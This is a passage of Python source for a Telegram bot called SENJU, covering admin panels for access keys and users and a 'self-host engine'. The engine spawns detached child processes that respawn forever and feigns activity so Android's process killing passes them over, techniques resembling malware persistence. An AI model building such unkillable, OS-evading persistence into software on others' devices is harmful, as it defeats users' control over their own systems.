        un  = f"@{info['username']}" if info.get('username') and info['username'] != 'NoUser' else f"ID:{u_id}"
        rem = info['expiry'] - datetime.now()
        d   = max(rem.days, 0)
        h   = max(rem.seconds // 3600, 0)
        m   = max((rem.seconds % 3600) // 60, 0)
        txt += f"{i}. {un}\n   🆔 `{u_id}`\n   ⌛ `{d}d {h}h {m}m` left\n"

    btns = []
    nav  = []
    if page > 0:        nav.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"UPAGE_{page-1}"))
    nav.append(          InlineKeyboardButton(f"{page+1}/{pages}",  callback_data=f"UPAGE_{page}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"UPAGE_{page+1}"))
    if nav: btns.append(nav)

    btns += [
        [InlineKeyboardButton("📋 Copy All Users",  callback_data='USERS_COPYALL'),
         InlineKeyboardButton("🔃 Refresh",         callback_data=f"UPAGE_{page}")],
        [InlineKeyboardButton("📢 Announce All",    callback_data='USERS_ANNOUNCE'),
         InlineKeyboardButton("🗑 Revoke Expired",  callback_data='USERS_PURGE')],
        [InlineKeyboardButton("« Back to Menu",     callback_data='BACK_MENU')],
    ]
    return txt, btns

def _build_key_list_panel(page: int = 0) -> tuple[str, list]:
    keys  = list(VALID_KEYS.items())
    PER   = 10
    total = len(keys)
    pages = max(1, (total + PER - 1) // PER)
    page  = max(0, min(page, pages - 1))
    chunk = keys[page * PER : (page + 1) * PER]

    txt = (
        f"╔══════════════════════════╗\n║  🔑  KEY LIST\n╚══════════════════════════╝\n"
        f"──────────────────────────\n"
        f"🔑 Total Pending: `{total}`\n"
        f"📄 Page {page+1}/{pages}\n"
        f"──────────────────────────\n"
    )
    for i, (k, v) in enumerate(chunk, page * PER + 1):
        ns      = f" — _{v['note']}_" if v.get('note') else ""
        created = v.get('created')
        age_str = ""
        if created:
            age = datetime.now() - created
            age_str = f" ({age.days}d {age.seconds//3600}h ago)"
        txt += f"{i}. `{k}`\n   ⏱ `{fmt_duration(v['mins'])}`{ns}{age_str}\n"

    btns = []
    nav  = []
    if page > 0:        nav.append(InlineKeyboardButton("⬅️", callback_data=f"KPAGE_{page-1}"))
    nav.append(          InlineKeyboardButton(f"{page+1}/{pages}", callback_data=f"KPAGE_{page}"))
    if page < pages - 1: nav.append(InlineKeyboardButton("➡️", callback_data=f"KPAGE_{page+1}"))
    if nav: btns.append(nav)

    btns += [
        [InlineKeyboardButton("📋 Copy All Keys",   callback_data='KEYS_COPYALL'),
         InlineKeyboardButton("🔃 Refresh",         callback_data=f"KPAGE_{page}")],
        [InlineKeyboardButton("🗑 Delete All Keys", callback_data='KEYS_DELETEALL'),
         InlineKeyboardButton("➕ Generate Key",    callback_data='KEYS_GENQUICK')],
        [InlineKeyboardButton("« Back to Menu",     callback_data='BACK_MENU')],
    ]
    return txt, btns

async def _handle_userkey_button(query, uid: int, data: str, context) -> bool:
    if not (data in ('TOOL_USERS', 'TOOL_KEYS') or
            data.startswith('UPAGE_') or data.startswith('KPAGE_') or
            data.startswith('USERS_') or data.startswith('KEYS_')):
        return False

    if not is_admin(uid):
        await query.message.edit_text(
            f"🔒 *Admin Only*\n{DIV}\nContact {FEEDBACK_TAG}", parse_mode='Markdown')
        return True

    if data == 'TOOL_USERS' or data.startswith('UPAGE_'):
        page = int(data[6:]) if data.startswith('UPAGE_') else context.user_data.get('upage', 0)
        context.user_data['upage'] = page
        txt, btns = _build_user_list_panel(page)
        try:
            await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                           parse_mode='Markdown')
        except Exception:
            await query.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                            parse_mode='Markdown')
        return True

    if data == 'TOOL_KEYS' or data.startswith('KPAGE_'):
        page = int(data[6:]) if data.startswith('KPAGE_') else context.user_data.get('kpage', 0)
        context.user_data['kpage'] = page
        txt, btns = _build_key_list_panel(page)
        try:
            await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                           parse_mode='Markdown')
        except Exception:
            await query.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                            parse_mode='Markdown')
        return True

    if data == 'USERS_COPYALL':
        users = list(VERIFIED_USERS.items())
        if not users:
            await query.answer("No active users.", show_alert=True); return True
        SEP = "=" * 60
        hdr = (f"{SEP}\n  SENJU — ACTIVE USERS EXPORT\n"
               f"  Total : {len(users)}\n"
               f"  Date  : {datetime.now().strftime('%Y-%m-%d %H:%M')}\n{SEP}\n\n")
        rows = []
        for i, (u_id, info) in enumerate(users, 1):
            un  = f"@{info['username']}" if info.get('username') and info['username'] != 'NoUser' else "NoUser"
            rem = info['expiry'] - datetime.now()
            d   = max(rem.days, 0); h = max(rem.seconds // 3600, 0)
            rows.append(f"{i}. {un}\n   UID    : {u_id}\n"
                        f"   Expiry : {fmt_expiry(info['expiry'])}\n"
                        f"   Left   : {d}d {h}h\n")
        f_obj = io.BytesIO((hdr + "\n".join(rows)).encode())
        f_obj.name = f"USERS_LIST_{len(users)}.txt"
        try:
            await query.message.reply_document(
                document=f_obj,
                caption=f"👥 *Active Users Export*\n`{len(users)}` users",
                parse_mode='Markdown')
        except Exception: pass
        return True

    if data == 'USERS_ANNOUNCE':
        context.user_data['wait_announce_text'] = True
        btns = [[InlineKeyboardButton("« Cancel", callback_data='TOOL_USERS')]]
        await query.message.edit_text(
            f"📢 *Announce to All Users*\n{DIV2}\n"
            f"📝 Type your announcement message:\n"
            f"_(will be sent to all `{len(VERIFIED_USERS)}` active users)_",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return True

    if data == 'USERS_PURGE':
        now     = datetime.now()
        expired = [u2 for u2, info in list(VERIFIED_USERS.items()) if info['expiry'] < now]
        for u2 in expired: VERIFIED_USERS.pop(u2, None)
        await query.answer(f"🗑 Removed {len(expired)} expired users.", show_alert=True)
        txt, btns = _build_user_list_panel(context.user_data.get('upage', 0))
        try: await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        except Exception: pass
        return True

    if data == 'KEYS_COPYALL':
        keys = list(VALID_KEYS.items())
        if not keys:
            await query.answer("No pending keys.", show_alert=True); return True
        SEP = "=" * 60
        hdr = (f"{SEP}\n  SENJU — PENDING KEYS EXPORT\n"
               f"  Total : {len(keys)}\n"
               f"  Date  : {datetime.now().strftime('%Y-%m-%d %H:%M')}\n{SEP}\n\n")
        rows = []
        for i, (k, v) in enumerate(keys, 1):
            rows.append(f"{i}. {k}\n   Duration: {fmt_duration(v['mins'])}\n"
                        f"   Note    : {v.get('note','') or 'None'}\n")
        f_obj = io.BytesIO((hdr + "\n".join(rows)).encode())
        f_obj.name = f"KEYS_LIST_{len(keys)}.txt"
        try:
            await query.message.reply_document(
                document=f_obj,
                caption=f"🔑 *Keys Export*\n`{len(keys)}` keys",
                parse_mode='Markdown')
        except Exception: pass
        return True

    if data == 'KEYS_DELETEALL':
        cnt = len(VALID_KEYS)
        VALID_KEYS.clear()
        await query.answer(f"🗑 Deleted {cnt} keys.", show_alert=True)
        txt, btns = _build_key_list_panel(0)
        try: await query.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        except Exception: pass
        return True

    if data == 'KEYS_GENQUICK':
        context.user_data['wait_keygen_quick'] = True
        btns = [[InlineKeyboardButton("« Cancel", callback_data='TOOL_KEYS')]]
        await query.message.edit_text(
            f"🔑 *Quick Key Generator*\n{DIV2}\n"
            f"📝 Type duration:\n_(e.g. `1h`, `1d`, `7d`, `1m`, `lifetime`)_",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return True

    return False

async def _handle_userkey_text(update, context, uid: int) -> bool:
    if not is_admin(uid): return False

    if context.user_data.get('wait_announce_text'):
        context.user_data['wait_announce_text'] = False
        msg_out = f"📢 *OFFICIAL ANNOUNCEMENT*\n{DIV}\n" + update.message.text.strip()
        count = 0
        for u in list(VERIFIED_USERS.keys()):
            try:
                await context.bot.send_message(chat_id=u, text=msg_out, parse_mode='Markdown')
                count += 1
            except Exception: pass
        await update.message.reply_text(f"✅ Announced to `{count}` users.", parse_mode='Markdown')
        txt, btns = _build_user_list_panel(context.user_data.get('upage', 0))
        await update.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                         parse_mode='Markdown')
        return True

    if context.user_data.get('wait_keygen_quick'):
        context.user_data['wait_keygen_quick'] = False
        t_str = update.message.text.strip()
        try:
            mins = parse_duration_to_mins(t_str)
            k    = f"SENJU-{secrets.token_hex(4).upper()}"
            VALID_KEYS[k] = {"mins": mins, "created": datetime.now(), "note": "quick"}
            await update.message.reply_text(
                f"✅ *Key Generated!*\n{DIV2}\n🔑 `{k}`\n⏱ `{fmt_duration(mins)}`",
                parse_mode='Markdown')
        except Exception as e:
            await update.message.reply_text(f"❌ Invalid duration: `{e}`", parse_mode='Markdown')
        txt, btns = _build_key_list_panel(context.user_data.get('kpage', 0))
        await update.message.reply_text(txt, reply_markup=InlineKeyboardMarkup(btns),
                                         parse_mode='Markdown')
        return True

    return False


# ╔══════════════════════════════════════════════════════════════════════╗
# ║        IMMORTAL SELF-HOST ENGINE  v4 — FOREVER ACTIVE              ║
# ║                                                                      ║
# ║  DESIGN:                                                             ║
# ║  • /selfhost start  → copies script, spawns DETACHED child          ║
# ║  • Child runs its OWN indestructible watchdog loop forever           ║
# ║  • Child watchdog catches EVERY possible error — restarts always     ║
# ║  • Parent monitor thread re-spawns child if subprocess dies          ║
# ║  • Heartbeat thread keeps Android from killing idle process          ║
# ║  • Bot-alive checker pings Telegram every 3min — if no response      ║
# ║    for 10min it force-restarts the bot loop inside child             ║
# ║  • PID file survives parent restart — monitor finds child again      ║
# ║  • NO atexit kill — parent dying never kills child                   ║
# ║  • NO time limit — runs forever                                      ║
# ╚══════════════════════════════════════════════════════════════════════╝

_SELF_HOST_LOCK        = threading.Lock()
_SELF_HOST_PROC        = None
_SELF_HOST_SCRIPT_PATH = None
_SELF_HOST_MONITOR_TH  = None
_SELF_HOST_STOP_EVENT  = threading.Event()
_SELF_HOST_PAUSED      = threading.Event()   # NEW: pause/resume support

# ── PID file ──────────────────────────────────────────────────────────────────
def _sh_pid_path() -> str:
    return os.path.join(os.path.expanduser("~"), "senju_selfhost.pid")

def _sh_write_pid(pid: int):
    try:
        with open(_sh_pid_path(), "w") as f:
            f.write(str(pid))
    except Exception:
        pass

def _sh_read_pid():
    try:
        with open(_sh_pid_path(), "r") as f:
            return int(f.read().strip())
    except Exception:
        return None

def _sh_clear_pid():
    try:
        os.remove(_sh_pid_path())
    except Exception:
        pass

def _sh_pid_alive(pid: int) -> bool:
    try:
        os.kill(pid, 0)
        return True
    except Exception:
        return False

# ── Script deployment ─────────────────────────────────────────────────────────
def _get_self_script_path() -> str:
    try:
        p = os.path.abspath(sys.argv[0])
        if os.path.isfile(p):
            return p
    except Exception:
        pass
    return os.path.abspath(__file__)

def _selfhost_copy_script() -> str:
    src  = _get_self_script_path()
    home = os.path.expanduser("~")
    candidates = [
        os.path.join(home, "senju_selfhost.py"),
        "/sdcard/senju_selfhost.py",
        "/data/data/ru.iiec.pydroid3/files/aarch64-linux-android/senju_selfhost.py",
        "/data/data/ru.iiec.pydroid3/files/senju_selfhost.py",
        os.path.join(os.path.dirname(os.path.abspath(src)), "senju_selfhost.py"),
        os.path.join(os.getcwd(), "senju_selfhost.py"),
    ]
    for dest in candidates:
        try:
            os.makedirs(os.path.dirname(dest) or ".", exist_ok=True)
            shutil.copy2(src, dest)
            # Verify the copy is readable
            with open(dest, "r", errors="ignore") as _f:
                if len(_f.read(100)) > 0:
                    return dest
        except Exception:
            continue
    # Last resort
    dest = src.replace(".py", "_selfhost.py")
    shutil.copy2(src, dest)
    return dest

# ── Child process spawner ─────────────────────────────────────────────────────
def _spawn_child(script_path: str) -> "subprocess.Popen":
    """
    Spawn the child process fully detached from the parent.
    - start_new_session=True  → SIGHUP never reaches child
    - DETACHED_PROCESS on Win → same effect
    - Unbuffered (-u)         → logs appear immediately
    - Stdout/stderr → log file with line buffering
    - Never raises — returns None on total failure
    """
    python_exe = sys.executable or "python3"
    cmd = [python_exe, "-u", script_path, "--child"]

    log_path = os.path.join(
        os.path.dirname(os.path.abspath(script_path)), "senju_selfhost.log"
    )
    try:
        log_fd = open(log_path, "a", buffering=1)
    except Exception:
        log_fd = subprocess.DEVNULL

    kwargs: dict = {"close_fds": True, "stdout": log_fd, "stderr": log_fd}
    if sys.platform.startswith("win"):
        kwargs["creationflags"] = (
            subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.DETACHED_PROCESS
        )
    else:
        kwargs["start_new_session"] = True   # fully detach — survives parent death

    try:
        proc = subprocess.Popen(cmd, **kwargs)
        _sh_write_pid(proc.pid)
        print(f"🚀 [SELFHOST] Spawned PID={proc.pid}  script={script_path}")
        return proc
    except Exception as e:
        print(f"❌ [SELFHOST] _spawn_child failed: {e}")
        return None


# ── Parent-side monitor thread ────────────────────────────────────────────────
def _selfhost_monitor_loop(script_path: str):
    """
    INDESTRUCTIBLE parent-side guardian.
    • Runs FOREVER — only /selfhost stop can kill it
    • Respawns child INSTANTLY on any death
    • Zero backoff for normal crashes — only tiny delay (1s) on rapid-crash loop
    • Never sleeps more than 1s — always responsive
    • Never raises — catches absolutely everything
    • Pauses when /selfhost pause called, instant resume on /selfhost start
    """
    global _SELF_HOST_PROC
    consecutive_fast_deaths = 0
    total_respawns          = 0
    last_spawn_time         = 0.0
    print("👁  [MONITOR] INDESTRUCTIBLE guardian started — FOREVER, no time limit")

    while not _SELF_HOST_STOP_EVENT.is_set():
        try:
            # ── Pause support — check every 0.5s ──────────────────────────
            if _SELF_HOST_PAUSED.is_set():
                _SELF_HOST_STOP_EVENT.wait(timeout=0.5)
                continue

            # ── Grab proc reference ───────────────────────────────────────
            with _SELF_HOST_LOCK:
                proc = _SELF_HOST_PROC

            if proc is None:
                # Nothing to watch yet — wait briefly
                _SELF_HOST_STOP_EVENT.wait(timeout=0.5)
                continue

            rc = proc.poll()
            if rc is None:
                # Child is alive — poll again very soon
                consecutive_fast_deaths = 0
                _SELF_HOST_STOP_EVENT.wait(timeout=1)
                continue

            # ── Child died ────────────────────────────────────────────────
            total_respawns += 1
            now = time.time()
            alive_for = now - last_spawn_time if last_spawn_time else 999

            if alive_for < 8:
                consecutive_fast_deaths += 1
            else:
                consecutive_fast_deaths = 0

            print(
                f"💀 [MONITOR] Child died rc={rc} | alive={alive_for:.1f}s "
                f"| respawn #{total_respawns} | fast_deaths={consecutive_fast_deaths}"
            )

            # Only delay if crashing in a tight loop (>5 rapid deaths)
            # Max delay: 5s — never more. Never give up.
            if consecutive_fast_deaths > 5:
                backoff = min(consecutive_fast_deaths - 5, 5)
                print(f"⏳ [MONITOR] Rapid-crash loop — tiny backoff {backoff}s")
                _SELF_HOST_STOP_EVENT.wait(timeout=backoff)

            if _SELF_HOST_STOP_EVENT.is_set():
                break

            # ── Instant respawn ───────────────────────────────────────────
            spawned = False
            for attempt in range(1, 999999):  # retry forever until success
                if _SELF_HOST_STOP_EVENT.is_set():
                    break
                try:
                    new_proc = _spawn_child(script_path)
                    if new_proc is not None:
                        last_spawn_time = time.time()
                        new_proc._spawn_time = last_spawn_time
                        with _SELF_HOST_LOCK:
                            _SELF_HOST_PROC = new_proc
                        print(f"✅ [MONITOR] Respawned PID={new_proc.pid} (attempt {attempt})")
                        spawned = True
                        break
                    else:
                        print(f"⚠️  [MONITOR] spawn returned None — retry {attempt}")
                        _SELF_HOST_STOP_EVENT.wait(timeout=1)
                except Exception as se:
                    print(f"⚠️  [MONITOR] spawn error attempt {attempt}: {se}")
                    _SELF_HOST_STOP_EVENT.wait(timeout=1)

            if not spawned:
                print("⚠️  [MONITOR] Could not respawn — stop event set, exiting monitor")
                break

        except Exception as loop_ex:
            # The monitor loop ITSELF must never crash — catch all
            print(f"⚠️  [MONITOR] Loop-level error (non-fatal): {loop_ex}")
            try:
                _SELF_HOST_STOP_EVENT.wait(timeout=0.5)
            except Exception:
                pass

    print("👁  [MONITOR] Exited — stop event received.")


# ── Heartbeat — prevents Android OOM from killing idle process ────────────────
def _start_selfhost_heartbeat():
    """
    Keeps Android/Linux from OOM-killing an idle process.
    • Writes timestamp file every 20s
    • Does a tiny CPU burst to appear non-idle
    • Allocates/frees small buffer to stay in memory active set
    • Never crashes — catches all exceptions
    """
    hb_path = os.path.join(os.path.expanduser("~"), "senju_heartbeat.txt")

    def _beat():
        while True:
            try:
                ts = datetime.now().isoformat()
                with open(hb_path, "w") as f:
                    f.write(f"ALIVE {ts} PID={os.getpid()}")
                # Tiny CPU op — prevents "idle process" classification
                _ = sum(i * i for i in range(500))
                # Small alloc/free — keep in memory active set
                _buf = bytearray(4096)
                del _buf
            except Exception:
                pass
            time.sleep(20)   # every 20s — more aggressive than before

    t = threading.Thread(target=_beat, daemon=True, name="SenjuHeartbeat")
    t.start()
    return t


# ── Bot-alive checker — detects silent death ──────────────────────────────────
# Runs inside CHILD. If bot stops responding to Telegram, force-exit
# so the watchdog restarts a fresh bot instance.
_BOT_LAST_ALIVE_TS = [time.time()]

def _start_bot_alive_checker():
    """
    Runs inside CHILD only.
    Pings Telegram /getMe every 60s (was 2min — now faster).
    • 3 consecutive fails (3 min) → os._exit(1) so watchdog restarts instantly
    • Handles ALL network errors — never crashes the checker thread itself
    • Resets fail counter on any success
    • No time limit — runs forever until forced exit
    """
    def _check():
        import urllib.request
        consecutive_fails = 0
        time.sleep(60)   # shorter grace period on startup

        while True:
            try:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/getMe"
                req = urllib.request.Request(
                    url, headers={"User-Agent": "SenjuBot/3.0"}
                )
                with urllib.request.urlopen(req, timeout=15) as r:
                    data = json.loads(r.read())
                if data.get("ok"):
                    _BOT_LAST_ALIVE_TS[0] = time.time()
                    consecutive_fails = 0
                else:
                    consecutive_fails += 1
                    print(f"⚠️  [BOT-ALIVE] getMe not ok (fail #{consecutive_fails}): {data.get('description','?')}")
            except Exception as ex:
                consecutive_fails += 1
                print(f"⚠️  [BOT-ALIVE] Ping fail #{consecutive_fails}: {ex}")

            if consecutive_fails >= 3:
                print(
                    f"☠️  [BOT-ALIVE] {consecutive_fails} consecutive fails "
                    f"— forcing os._exit(1) for watchdog restart"
                )
                os._exit(1)

            time.sleep(60)   # check every 60s — was 120s

    t = threading.Thread(target=_check, daemon=True, name="BotAliveChecker")
    t.start()
    return t


# ── Status ────────────────────────────────────────────────────────────────────
def _selfhost_status() -> str:
    with _SELF_HOST_LOCK:
        proc = _SELF_HOST_PROC
    if proc is not None:
        rc = proc.poll()
        if rc is None:
            return f"✅ Running (PID: {proc.pid})"
        return f"💀 Exited (code {rc}) — monitor respawning..."
    pid = _sh_read_pid()
    if pid and _sh_pid_alive(pid):
        return f"✅ Running (PID: {pid}, prev session)"
    return "❌ Not running"

def _stop_selfhost_monitor():
    global _SELF_HOST_MONITOR_TH
    _SELF_HOST_STOP_EVENT.set()
    th = _SELF_HOST_MONITOR_TH
    if th and th.is_alive():
        th.join(timeout=3)
    _SELF_HOST_MONITOR_TH = None

def _kill_self_host_process():
    global _SELF_HOST_PROC, _SELF_HOST_MONITOR_TH
    # Signal monitor to stop
    _SELF_HOST_STOP_EVENT.set()
    _SELF_HOST_PAUSED.clear()

    # Wait for monitor thread to exit (max 3s)
    th = _SELF_HOST_MONITOR_TH
    if th and th.is_alive():
        th.join(timeout=3)
    _SELF_HOST_MONITOR_TH = None

    # Kill child process
    with _SELF_HOST_LOCK:
        proc = _SELF_HOST_PROC
        _SELF_HOST_PROC = None

    if proc is not None:
        try:
            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=2)
                except Exception:
                    pass
                if proc.poll() is None:
                    proc.kill()
        except Exception:
            pass

    # Also kill by saved PID file (handles leftover sessions)
    pid = _sh_read_pid()
    if pid and _sh_pid_alive(pid):
        for sig in (signal.SIGTERM, signal.SIGKILL):
            try:
                os.kill(pid, sig)
                time.sleep(0.5)
                if not _sh_pid_alive(pid):
                    break
            except Exception:
                pass

    _sh_clear_pid()

    # CRITICAL: reset stop event so next launch works
    _SELF_HOST_STOP_EVENT.clear()
    print("🛑 [SELFHOST] Process killed and events reset.")

def _drain_telegram_session_sync(token: str, max_attempts: int = 30):
    """
    Synchronous Telegram session drainer.
    Called before spawning child to prevent Conflict errors.
    Hammers getUpdates until 2 clean OK responses in a row.
    """
    import urllib.request as _ur

    base = f"https://api.telegram.org/bot{token}"

    # Step 1 — delete webhook
    for _ in range(3):
        try:
            req = _ur.Request(
                f"{base}/deleteWebhook",
                data=b"drop_pending_updates=true",
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )
            _ur.urlopen(req, timeout=10)
            break
        except Exception:
            time.sleep(1)

    # Step 2 — hammer getUpdates until 2 clean OK in a row
    clean = 0
    url   = f"{base}/getUpdates?timeout=0&limit=1&offset=-1"
    for attempt in range(max_attempts):
        try:
            with _ur.urlopen(url, timeout=10) as r:
                data = json.loads(r.read())
            if data.get("ok"):
                clean += 1
                print(f"\u2705 [DRAIN] Clean #{clean} (attempt {attempt+1})")
                if clean >= 2:
                    time.sleep(3)
                    return True
                time.sleep(1)
            else:
                clean = 0
                err = data.get("description", "").lower()
                print(f"\u23f3 [DRAIN] Not clean ({err}) attempt {attempt+1}")
                time.sleep(2)
        except Exception as ex:
            clean = 0
            print(f"\u23f3 [DRAIN] Attempt {attempt+1} error: {ex}")
            time.sleep(2)

    print("\u26a0\ufe0f  [DRAIN] Could not fully drain — proceeding anyway")
    return False


def _launch_self_host() -> tuple:
    global _SELF_HOST_PROC, _SELF_HOST_SCRIPT_PATH, _SELF_HOST_MONITOR_TH
    try:
        # Step 1 — Kill existing child & stop old monitor
        _kill_self_host_process()
        _SELF_HOST_STOP_EVENT.clear()
        _SELF_HOST_PAUSED.clear()

        # Step 2 — Drain parent Telegram session BEFORE spawning child
        print("\u23f3 [LAUNCH] Draining Telegram session before child spawn...")
        _drain_telegram_session_sync(BOT_TOKEN)

        # Step 3 — Deploy fresh copy of this script
        script_path = _selfhost_copy_script()
        _SELF_HOST_SCRIPT_PATH = script_path

        # Step 4 — Spawn detached child
        proc = _spawn_child(script_path)
        if proc is None:
            return False, (
                "\u274c Failed to spawn child process.\n"
                "\U0001f4a1 Check Python executable and file permissions."
            )

        proc._spawn_time = time.time()
        with _SELF_HOST_LOCK:
            _SELF_HOST_PROC = proc

        # Step 5 — Start parent-side indestructible monitor
        _SELF_HOST_STOP_EVENT.clear()
        mon = threading.Thread(
            target=_selfhost_monitor_loop,
            args=(script_path,),
            daemon=True,
            name="SelfHostMonitor"
        )
        mon.start()
        _SELF_HOST_MONITOR_TH = mon

        log_dir = os.path.dirname(os.path.abspath(script_path))
        return True, (
            f"\u2705 *Self-host ACTIVE \u2014 FOREVER 24/7!*\n"
            f"{chr(9472)*34}\n"
            f"\U0001f194 PID          : `{proc.pid}`\n"
            f"\U0001f4c1 Script       : `{script_path}`\n"
            f"\U0001f40d Python       : `{sys.executable}`\n"
            f"\U0001f4cb Log          : `{log_dir}/senju_selfhost.log`\n"
            f"{chr(9472)*34}\n"
            f"\U0001f501 Child watchdog    : *ON* \u2014 instant restart on crash\n"
            f"\U0001f441 Parent monitor    : *ON* \u2014 respawns if subprocess dies\n"
            f"\U0001f493 Heartbeat         : *ON* \u2014 every 20s anti-OOM\n"
            f"\U0001f3e5 Bot-alive checker : *ON* \u2014 ping every 60s\n"
            f"\u23f1 Time limit        : *NONE \u2014 runs forever*\n"
            f"\U0001f4a4 Sleep on crash    : *NONE \u2014 instant respawn*\n"
            f"{chr(9472)*34}\n"
            f"\U0001f6ab Closing Pydroid3/Termux will *NOT* stop the bot.\n"
            f"\U0001f4db Only `/selfhost stop` can stop it."
        )
    except Exception as e:
        import traceback as _tb
        return False, f"\u274c Launch error: {e}\n```{_tb.format_exc()[-600:]}```"

async def cmd_selfhost(update: "Update", context: "ContextTypes.DEFAULT_TYPE"):
    """
    /selfhost [start|stop|restart|status|log]
    Admin only — controls the 24/7 self-hosted background bot.
    """
    uid = update.effective_user.id if update.effective_user else 0
    if not is_admin(uid):
        await update.message.reply_text("🚫 Admin only.")
        return

    args   = context.args or []
    action = args[0].lower() if args else "status"

    if action == "status":
        status    = _selfhost_status()
        script    = _SELF_HOST_SCRIPT_PATH or _get_self_script_path()
        pid_f     = _sh_read_pid()
        mon_alive = _SELF_HOST_MONITOR_TH is not None and _SELF_HOST_MONITOR_TH.is_alive()
        hb_info   = "N/A"
        try:
            with open(os.path.join(os.path.expanduser("~"), "senju_heartbeat.txt")) as f:
                hb_info = f.read().strip()
        except Exception:
            pass
        last_ping_age = int(time.time() - _BOT_LAST_ALIVE_TS[0])
        await update.message.reply_text(
            f"🖥 *Self-Host Status*\n{'─'*32}\n"
            f"📊 Process  : {status}\n"
            f"📋 PID File : `{pid_f or 'none'}`\n"
            f"👁 Monitor  : {'✅ ON' if mon_alive else '❌ OFF'}\n"
            f"💓 Heartbeat: `{hb_info}`\n"
            f"🏥 Last Ping: `{last_ping_age}s ago`\n"
            f"📁 Script   : `{script}`\n"
            f"🐍 Python   : `{sys.executable}`\n\n"
            f"`/selfhost start`   — launch forever\n"
            f"`/selfhost stop`    — stop\n"
            f"`/selfhost restart` — restart\n"
            f"`/selfhost log`     — view log",
            parse_mode='Markdown'
        )

    elif action == "start":
        if _IS_CHILD_PROCESS:
            await update.message.reply_text(
                "✅ *This bot IS already the self-hosted instance.*\n"
                "It is running 24/7 with indestructible watchdog.\n"
                "No need to start again.",
                parse_mode='Markdown'
            )
            return
        msg = await update.message.reply_text(
            "⏳ *Launching 24/7 self-hosted bot…*\n"
            "_Copying → spawning detached process → starting monitors…_",
            parse_mode='Markdown'
        )
        ok, detail = _launch_self_host()
        try:
            await msg.delete()
        except Exception:
            pass
        await update.message.reply_text(detail, parse_mode='Markdown')

    elif action == "stop":
        _kill_self_host_process()
        await update.message.reply_text(
            "🛑 *Self-host stopped.*\n"
            "All monitors stopped. Use `/selfhost start` to relaunch.",
            parse_mode='Markdown'
        )

    elif action in ("restart", "reload"):
        if _IS_CHILD_PROCESS:
            await update.message.reply_text(
                "⚠️ This is the child — its own watchdog handles restarts.\n"
                "Use parent session for `/selfhost restart`.",
                parse_mode='Markdown'
            )
            return
        msg = await update.message.reply_text("🔄 *Restarting…*", parse_mode='Markdown')
        ok, detail = _launch_self_host()
        try:
            await msg.delete()
        except Exception:
            pass
        await update.message.reply_text(detail, parse_mode='Markdown')

    elif action == "log":
        script   = _SELF_HOST_SCRIPT_PATH or _get_self_script_path()
        log_path = os.path.join(os.path.dirname(os.path.abspath(script)),
                                "senju_selfhost.log")
        try:
            with open(log_path, "r", errors="ignore") as f:
                lines = f.readlines()
            tail  = "".join(lines[-40:]).strip()
            await update.message.reply_text(
                f"📋 *Log* (last 40/{len(lines)} lines)\n`{log_path}`\n"
                f"{'─'*28}\n```\n{tail[-3800:] or '(empty)'}\n```",
                parse_mode='Markdown'
            )
        except FileNotFoundError:
            await update.message.reply_text(
                f"❌ No log file found at:\n`{log_path}`",
                parse_mode='Markdown'
            )
        except Exception as e:
            await update.message.reply_text(f"❌ Log error: {e}")

    else:
        await update.message.reply_text(
            "❓ Usage:\n"
            "`/selfhost start` — 24/7 forever\n"
            "`/selfhost stop`\n"
            "`/selfhost restart`\n"
            "`/selfhost status`\n"
            "`/selfhost log`",
            parse_mode='Markdown'
        )


async def _force_takeover(bot_token: str):
    """
    Kill any existing getUpdates session HARD.
    Strategy:
    1. POST deleteWebhook to clear any webhook
    2. Hammer getUpdates with timeout=0 until we get two clean 'ok' in a row
    3. Sleep 3s after success so Telegram fully releases the session
    Never raises — always returns (True/False).
    """
    import httpx

    base = f"https://api.telegram.org/bot{bot_token}"
    print("⚔️  [TAKEOVER] Forcing old instance offline...")

    async with httpx.AsyncClient(timeout=20) as client:
        # Step 1 — nuke any webhook first
        for _ in range(3):
            try:
                await client.post(f"{base}/deleteWebhook",
                                  json={"drop_pending_updates": True})
                break
            except Exception:
                await asyncio.sleep(1)

        # Step 2 — hammer getUpdates until two clean responses in a row
        clean_streak = 0
        for attempt in range(60):   # up to 60 × 1s = 60s max
            try:
                r = await client.get(
                    f"{base}/getUpdates",
                    params={"timeout": 0, "limit": 1, "offset": -1},
                )
                data = r.json()
                if data.get("ok"):
                    clean_streak += 1
                    print(f"✅ [TAKEOVER] Clean response #{clean_streak} (attempt {attempt+1})")
                    if clean_streak >= 2:
                        # Extra sleep — Telegram needs time to release old session
                        await asyncio.sleep(3)
                        print("✅ [TAKEOVER] Old instance fully terminated.")
                        return True
                    await asyncio.sleep(1)
                    continue

                err = data.get("description", "").lower()
                clean_streak = 0
                if "conflict" in err:
                    print(f"⏳ [TAKEOVER] Conflict still active (attempt {attempt+1}/60)...")
                    await asyncio.sleep(2)
                elif "too many requests" in err:
                    await asyncio.sleep(5)
                else:
                    # Unknown response — wait and retry
                    await asyncio.sleep(2)

            except Exception as ex:
                clean_streak = 0
                print(f"⏳ [TAKEOVER] Attempt {attempt+1} error: {ex} — retrying...")
                await asyncio.sleep(2)

    print("⚠️  [TAKEOVER] Could not fully takeover after 60 attempts — proceeding anyway.")
    return False


# ── Global event-loop health watchdog ────────────────────────────────────────
# Runs in a daemon thread and checks if the asyncio event loop is still
# processing tasks. If it goes silent for >120s, it forcefully exits the
# process so the outer watchdog can restart a fresh one.
_LOOP_HEARTBEAT_TS  = [time.time()]   # updated every iteration of main wait loop
_LOOP_HEALTH_ACTIVE = [False]

def _start_loop_health_watchdog(loop_ref: list):
    """
    Background thread — kills the process if the event loop stops ticking
    for more than 120 seconds (frozen loop = bot silently dead).
